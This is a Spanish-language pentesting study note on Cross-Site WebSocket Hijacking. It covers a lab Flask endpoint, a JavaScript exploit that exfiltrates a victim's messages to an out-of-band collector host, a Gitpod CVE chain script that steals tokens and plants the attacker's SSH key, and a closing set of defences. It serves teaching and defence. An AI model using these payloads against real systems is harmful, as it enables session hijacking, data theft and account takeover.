---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - WebSockets
Descripción: "El Cross-Site WebSocket Hijacking (CSWH) es el ataque propio de los WebSockets: un CSRF sobre el handshake del WebSocket"
Fecha de actualización: 2026-12-29
Nota previa: "[[03 - Explotación de SQLi vía WebSockets]]"
Nota siguiente: "[[05 - Autenticación y autorización en WebSockets]]"
Area: "[[WebSockets.base|WebSockets]]"
---

El `Cross-Site WebSocket Hijacking` (CSWH) es el ataque **propio** de los WebSockets: <mark style="background: #ADCCFFA6;">un [[01 - Fundamentos y defensas de CSRF|CSRF]] sobre el **handshake** del WebSocket</mark>. Su gravedad viene de un detalle del protocolo: los WebSockets **no** están tan atados a la Same-Origin Policy como las peticiones HTTP.

# Por qué CSWH es peor que un CSRF normal

En un [[01 - Fundamentos y defensas de CSRF|CSRF]] clásico, la SOP te deja **enviar** una petición cross-origin pero **no leer** la respuesta. Con WebSockets es distinto: <mark style="background: #FFB86CA6;">una vez establecida la conexión cross-origin, el atacante tiene acceso de **lectura y escritura** completo</mark> a los datos que fluyen por ella. Es un CSRF con respuesta legible.

# La vulnerabilidad

Una app de mensajería que ahora exige **login**. Usa prepared statements (no hay SQLi) y guarda la sesión en la cookie de Flask (`logged_in`, `user`). El endpoint WebSocket:

```python
@sock.route('/messages')
def messages(sock):
    if not session.get('logged_in'):
        sock.send('{"error":"Unauthorized"}')
        return
    while True:
        data = sock.receive(timeout=1)
        if data == '!get_messages':
            username = session.get('user', '')
            messages = fetch_messages(username)
            sock.send(json.dumps({'messages': [m[0] for m in messages]}))
```

<mark style="background: #FF5582A6;">El endpoint autentica **solo** con la cookie de sesión, sin token anti-CSRF ni validación del `Origin`</mark> → vulnerable a CSWH. El handshake que envía el navegador incluye la cookie:

```http
GET /messages HTTP/1.1
Host: 172.17.0.2
Connection: Upgrade
Upgrade: websocket
Origin: http://172.17.0.2
Cookie: session=eyJsb2dnZWRfaW4iOnRydWUsInVzZXIiOiJodGItc3RkbnQifQ...
Sec-WebSocket-Key: tVXWWL8gHBYaiixIRZvehw==
```

## Confirmar

Con [[01 - Análisis de WebSockets en Burp|Burp]] (clone del handshake), abrimos una conexión nueva cambiando el `Origin` a uno ajeno pero manteniendo la cookie de la víctima:

```http
GET /messages HTTP/1.1
Origin: http://crossdomain.htb
Cookie: session=eyJsb2dnZWRfaW4iOnRydWUs...
Upgrade: websocket
```

Enviamos `!get_messages` y el servidor **responde con los mensajes**. <mark style="background: #8000E1A6;">Si basta la cookie (sin validar el `Origin`), es CSWH</mark>.

# Explotación

Alojamos JS malicioso en un sitio nuestro. Cuando la víctima (logueada en la app) lo visita, su navegador abre la conexión WebSocket enviando **su** cookie de sesión, y —al no aplicar la SOP a los datos— nuestro código lee las respuestas como la víctima:

```html
<script>
const socket = new WebSocket('ws://172.17.0.2/messages');
socket.onopen = () => socket.send('!get_messages');
socket.addEventListener('message', ev => {
  fetch('http://<id>.oast.fun/', {method:'POST', mode:'no-cors', body: ev.data});
});
</script>
```

Cadena: el admin visita `cwshpayload.htb` → el JS abre la conexión como el admin → exfiltra sus mensajes a nuestro servidor OOB (Burp Collaborator / `interactsh`). Como la SOP no aplica, podemos mandar **múltiples** mensajes y reaccionar dinámicamente — control total del canal en el contexto de la víctima.

> [!warning]+ El caveat que lo mata… solo contra un atacante verdaderamente cross-**site**
> <mark style="background: #FFB8EBA6;">Para que este CSWH "vainilla" funcione, la cookie de sesión debe tener `SameSite=None`</mark>. Los navegadores modernos aplican `SameSite=Lax` **por defecto** si el atributo no se especifica, lo que impide que la cookie viaje en una conexión abierta desde `evil.com`. Eso ha subido mucho el listón del escenario clásico.
>
> Pero la afirmación solo vale mientras el atacante esté en **otro sitio**, y esa precondición se cae más a menudo de lo que parece — ver la sección siguiente. Ver también [[01 - Fundamentos y defensas de CSRF|SameSite y CSRF]].


> [!tip]+ El mismo fallo, pero en `localhost`
> La validación ausente del `Origin` no es solo un problema de servidores en internet. Las extensiones del IDE levantan servidores WebSocket en `127.0.0.1` sin validar `Origin` porque «solo escuchan en local», y cualquier página que visite el desarrollador puede hablarles. El ataque es idéntico al de arriba y la defensa también; lo que cambia es el descubrimiento del puerto y que hoy se interpone Local Network Access. En [[08 - El puesto del desarrollador - servidores locales de las extensiones]].

# Por qué `SameSite` no es la defensa que parece

Aquí está el matiz que convierte el CSWH en un hallazgo crítico y no en una curiosidad histórica, y es un error de triaje habitual: <mark style="background: #FF5582A6;">`SameSite` se define sobre el *site*, no sobre el *origin*</mark>.

Un *site* es **esquema + dominio registrable** (el `eTLD+1` de la [Public Suffix List](https://publicsuffix.org/)). Las consecuencias son directas:

| Origen del atacante | ¿Same-site con `app.target.com`? | ¿Viaja la cookie `Lax`/`Strict`? |
| - | - | - |
| `https://evil.com` | No | No |
| `https://otra.target.com` | **Sí** | <mark style="background: #FFB86CA6;">**Sí**</mark> |
| `https://target.com` | Sí | Sí |
| `http://app.target.com` | No (cambia el esquema) | No |

<mark style="background: #8000E1A6;">O sea: `SameSite` no distingue subdominios en absoluto</mark>. Si consigues servir JavaScript desde **cualquier** host bajo el mismo dominio registrable, `SameSite` deja de aportar nada, ni siquiera en `Strict`. Y hay tres maneras habituales de conseguirlo:

1. Un [[01 - Identificación y explotación de Subdomain Takeover|subdomain takeover]] de un registro DNS huérfano.
2. Un XSS en cualquier subdominio, por irrelevante que sea el servicio.
3. <mark style="background: #FF5582A6;">Una **feature del producto** que reparte subdominios a los usuarios</mark> — y esta es la que se pasa por alto, porque no es un bug: es el diseño.

## El caso canónico: Gitpod (`CVE-2023-0957`)

Gitpod daba a cada usuario un *workspace* en `https://<workspace>.<cluster>.gitpod.io`, con capacidad de servir contenido. Su API JSON-RPC viajaba sobre WebSocket, autenticada **solo por cookie** y sin validación efectiva del `Origin`: un handshake con el `Origin` manipulado a una URL de workspace devolvía `101 Switching Protocols`.

Como el workspace del atacante es same-site con `gitpod.io`, <mark style="background: #FFB86CA6;">las cookies de la víctima viajaban con el handshake aunque fueran `Lax`</mark>. El resto es encadenar llamadas JSON-RPC en la sesión de la víctima:

```javascript
// Servido desde un workspace controlado por el atacante — same-site con gitpod.io
const ws = new WebSocket('wss://gitpod.io/api/v1');
ws.onopen = () => {
  send('getLoggedInUser');      // recon: quién es la víctima
  send('getGitpodTokens');      // tokens de la cuenta
  send('getOwnerToken');
  send('addSSHPublicKey', [ATTACKER_PUBKEY]);   // ← persistencia
};
```

El último método es el que cierra la cadena: el atacante inscribe **su** clave SSH en la cuenta de la víctima y entra por SSH a cualquier workspace suyo, con acceso a su código y a sus credenciales. NVD lo clasifica como **CWE-1385** (*Missing Origin Validation in WebSockets*) con **CVSS 9.6 (crítico)**, corregido en `release-2022.11.2`.

> [!important]+ El detalle de tradecraft que merece la pena robar
> El primer intento sirvió el payload con `gp ports expose 8080` y un `python -m http.server`, y **falló**: la URL que genera el reenvío de puertos hacía que la aplicación extrajera mal el nombre del workspace con su expresión regular. La solución fue más elegante que buscar otro host: el workspace ejecuta un servidor de VS Code, así que <mark style="background: #8000E1A6;">parchearon el manejador de `/version` —que normalmente devuelve el commit en texto plano— para que respondiera `text/html` con el HTML del atacante</mark>, y mataron el proceso para que el supervisor lo reiniciase con el código modificado.
>
> La lección generalizable para un engagement: cuando `SameSite` te bloquea, <mark style="background: #FF5582A6;">la pregunta no es «¿dónde alojo mi payload?» sino «¿qué endpoint *dentro del sitio* puedo hacer que devuelva HTML?»</mark>. Un endpoint que refleja contenido con el `Content-Type` equivocado, un subidor de archivos que sirve desde el mismo dominio, un *error page* configurable: cualquiera de ellos convierte un atacante cross-site en uno same-site, y con él se cae toda la familia de defensas basadas en `SameSite`.

Por eso la recomendación operativa de 2026 no es «comprueba si la cookie es `SameSite=None`» sino **«comprueba si el atacante puede ejecutar código en algún punto del dominio registrable»**. Si la respuesta es sí, trata el endpoint WebSocket como si estuviera expuesto a internet sin autenticación.

Dónde encaja esta comprobación dentro del recorrido completo, en el [[08 - Playbook de WebSockets|playbook]].

# Prevención

Prevenir el CSRF sobre el handshake previene el CSWH:

- <mark style="background: #FFB86CA6;">**Validar el `Origin`**</mark> del handshake contra una allowlist.
- **Tokens anti-CSRF** en el handshake (no confiar solo en la cookie).
- **`SameSite=Lax`/`Strict`** en la cookie de sesión — útil, pero <mark style="background: #FFB8EBA6;">**no** contra un atacante que controle cualquier host del dominio registrable</mark>: es mitigación, no control.
- **Autenticación propia del canal**: un token de corta vida pedido por la aplicación y enviado como primer mensaje del socket, en vez de confiar en la cookie del handshake. Es lo único que sobrevive a un atacante same-site.
- **`Sec-Fetch-Site`** (ver el callout de abajo) — la comprobación que sí distingue `same-origin` de `same-site`.

Cerramos las técnicas WebSocket. Las herramientas (websocat, STEWS) y la prevención general, en [[07 - Herramientas, detección y prevención de WebSockets|la nota de cierre]].

> [!info]+ La defensa moderna también cubre el handshake
> El handshake de un WebSocket es una petición HTTP normal, así que <mark style="background: #FFB8EBA6;">lleva `Sec-Fetch-Site` igual que cualquier otra</mark>: un middleware de [[09 - Fetch Metadata y el diseño anti-CSRF de 2026|Fetch Metadata]] que rechace lo que no sea `same-origin` cierra el CSWH sin tokens ni validación manual de `Origin`. En Go, `CrossOriginProtection` lo cubre de oficio. Es la razón por la que la recomendación de 2026 para CSWH ya no es "valida el `Origin`" sino "aplica la misma política de aislamiento que al resto de la API".

## Referencias

- PortSwigger — [Cross-site WebSocket hijacking](https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking)
- HTB Academy — *Session Security* / [[01 - Fundamentos y defensas de CSRF|CSRF]]
- HTB Academy — *Modern Web Exploitation Techniques* (base, 2023)
- Snyk Labs — [Gitpod remote code execution 0-day vulnerability via WebSockets](https://labs.snyk.io/resources/gitpod-remote-code-execution-vulnerability-websockets/) (Elliot Ward, 27-feb-2023) — la cadena completa: el `Origin` aceptado desde un workspace, el razonamiento de *site* frente a *origin*, los métodos JSON-RPC encadenados hasta `addSSHPublicKey` y el truco de parchear el manejador `/version` del servidor de VS Code para servir el payload desde dentro del sitio
- [NVD — CVE-2023-0957](https://nvd.nist.gov/vuln/detail/CVE-2023-0957) — CWE-1385 (*Missing Origin Validation in WebSockets*), CVSS 9.6 crítico, corregido en `release-2022.11.2`. Verificado el 2026-12-29
- [Public Suffix List](https://publicsuffix.org/) — la lista que define el dominio registrable y, con él, qué cuenta como *same-site*
